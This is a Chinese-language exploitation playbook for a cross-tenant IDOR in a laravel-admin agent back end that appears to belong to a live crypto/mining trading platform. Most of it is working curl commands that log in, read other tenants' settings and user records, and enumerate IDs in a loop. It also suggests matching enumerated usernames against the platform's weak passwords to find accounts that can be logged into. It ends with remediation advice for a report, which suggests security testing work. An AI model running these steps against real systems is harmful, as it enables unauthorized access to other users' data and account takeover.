# laravel-admin 代理后台编辑页跨租户 IDOR（读侧缺归属校验）

适用：Laravel + z-song/laravel-admin 二开的多租户/多代理后台（登录页 `/adminlink/auth/login`、页面含
`<meta name="csrf-token">`、cookie 带 `*_session`）。本例后端为「代理工作台」，一个代理只能看到自己名下
的用户与策略行。

## 0. 前置
- 一个代理管理员账号（本例 1241 / <REDACTED>，或另开一个 1240 / <REDACTED> 做对照）。
- 目标行 id 全局连续（实测 ai-settings 约 1–3737，前端用户 uid 5 位数，均可枚举）。
- 工具：curl + cookie jar。Cloudflare 前置 DNS 不稳时用 `--resolve TARGET:443:<边缘IP>` 固定，并加
  `--noproxy '*'` 排除本机代理。

## 1. 登录拿会话（Laravel 表单登录，必须带 _token）

```bash
HOST=https://TARGET
curl -sS -k --noproxy '*' -c cj.txt "$HOST/adminlink/auth/login" -o login.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' login.html | head -1 | sed 's/.*value="//;s/"//')

curl -sS -k --noproxy '*' -b cj.txt -c cj.txt -D- -o /dev/null \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'username=1241' \
  --data-urlencode 'password=<REDACTED>' \
  --data-urlencode 'remember=1' \
  "$HOST/adminlink/auth/login"
# 判据：302 Location: .../adminlink
# 复核：GET /adminlink → title 含 "Admin | 代理工作台"（或该产品对应的工作台标题）
```

## 2. 先证明「我的作用域里没有这个 id」（否则后面的 200 不算越权）

```bash
# ai 策略行：每行一个 <tr data-key="...">
curl -sS -k --noproxy '*' -b cj.txt "$HOST/adminlink/agent-ai-settings" \
  | grep -o 'data-key="[0-9]*"' | sort -u
# 实测：代理 1241 → 1551-1558；代理 1240 → 1593-1600；代理 1000 → 3726-3737（三套不重叠）
# 矿机行同理：/adminlink/agent-mining-settings（1581-1586 / 1587-1592 / 3738-3743）

# 用户列表：确认自己名下只有 N 个下线
curl -sS -k --noproxy '*' -b cj.txt "$HOST/adminlink/users" | grep -c '<tr'
```

## 3. 跨租户读取闭环（最强判据：对方刚写的唯一值，我能读到）

用对照代理（1240）在自己名下某行写入唯一标记值：

```bash
# B=1240 会话 cj_b.txt，行 1593 属于 B
TOKENB=$(curl -sS -k --noproxy '*' -b cj_b.txt "$HOST/adminlink/agent-ai-settings/1593/edit" \
  | grep -o 'name="_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//')

curl -sS -k --noproxy '*' -b cj_b.txt -D- -o /dev/null \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKENB" \
  --data-urlencode '_method=PUT' \
  --data-urlencode 'max_yield_rate=4.4444' \
  "$HOST/adminlink/agent-ai-settings/1593"
# 判据：302（写成功）
```

用本会话（1241，列表里没有 1593）读该行：

```bash
curl -sS -k --noproxy '*' -b cj.txt -w '\nHTTP %{http_code} size=%{size_download}\n' \
  "$HOST/adminlink/agent-ai-settings/1593/edit" | grep -E 'max_yield_rate|HTTP'
# 命中：HTTP 200 + name="max_yield_rate" value="4.4444"
```

写侧对照（证明只有读侧缺失）：

```bash
curl -sS -k --noproxy '*' -b cj.txt -o /dev/null -w 'HTTP %{http_code}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode '_method=PUT' \
  --data-urlencode 'max_yield_rate=8.8888' \
  "$HOST/adminlink/agent-ai-settings/1593"
# 命中：HTTP 403 Forbidden；回 B 会话读 1593 仍是 4.4444 → 未写入
```

矿机配置同构：`PUT /adminlink/agent-mining-settings/1587` → 403；GET `.../1587/edit` → 200，可读
`duration_days`、`profit_rate`。

## 4. 前端用户面同构：/adminlink/users/{uid}/edit

```bash
# 读：任意 uid 都能 200 渲染，正文含用户名/用户状态/交易状态/秒合约控制
curl -sS -k --noproxy '*' -b cj.txt -w '\nHTTP %{http_code}\n' \
  "$HOST/adminlink/users/51589/edit" | grep -A1 -E '用户名|HTTP'
# 实测：200 / 46141B / 用户名=1240；51591→11985，51592→11986，3→browser_test_20260710，
#       10→demo_eaohyxomat，1/2/246→404

# 写：同路径 PUT 被作用域校验拦掉
curl -sS -k --noproxy '*' -b cj.txt -o /dev/null -w 'HTTP %{http_code}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode '_method=PUT' \
  --data-urlencode 'status=on' --data-urlencode 'trade_status=on' \
  --data-urlencode 'second_contract_override=win' \
  "$HOST/adminlink/users/51589"
# 命中：403 Forbidden。对照：同参数打自己名下 53555 → 302 且回读 selected 盈利
```

## 5. 批量枚举（只读，务必限速并先确认单发命中）

```bash
for id in 1 50 200 800 1500 2500 3000 3500; do
  printf '%s ' "$id"
  curl -sS -k --noproxy '*' -b cj.txt -o /dev/null -w '%{http_code}\n' \
    "$HOST/adminlink/agent-ai-settings/$id/edit"
  sleep 0.3
done
# 实测：全 200（约 44.5KB，能读不同代理的币种/收益率配置）；4000、999999 → 404（上界）
```

用户面同理，5 位 uid 顺序枚举即可拿到 用户名 + uid 对应表，再配合平台弱口令（前端账号大量 123456）
定位可登录账号。

## 6. 判据与常见失败原因

| 现象 | 结论 |
|---|---|
| 200 且正文含该行字段（`value="..."` / `用户名`） | 读侧 IDOR 成立 |
| 200 但是登录页 / 302 → /adminlink/auth/login | 会话失效，重新 §1 |
| 403（laravel-admin Forbidden） | 该资源**读侧也做了归属校验**（本例写侧就是 403，可作对照基线） |
| 404 | id 不存在或已越过表上界，换区间 |
| 行 id 在本会话的 grid 里出现 | 是自己名下，不算越权，必须换一个不在列表内的 id |
| grid 的 `<tr data-key>` 和 edit 用不同 id 空间时 | 以 edit 页能渲染出的字段为准，不要只比列表 |

## 7. 同批阴性面（避免重复投入）
- `/adminlink/referral-settings`：三个代理账号（1241/1240/1000）均返回「无权访问」——超管专属，无 IDOR。
- `/adminlink/agent-market-risks`：控制台 `.risk-card=0`、无 coin id，GET/POST `/agent-market-risks/{id}` → 405，
  不存在按 id 的读写面。

## 8. 修复建议（给报告用）
在 edit/show 路由上补与 grid 相同的租户 scope（Laravel 侧可用全局 scope 或 `->where('agent_id', auth()->id())`
的 route binding），不要只在 update/destroy 里做归属判断；同时把 id 改为不可枚举（UUID）以降低批量读取价值。
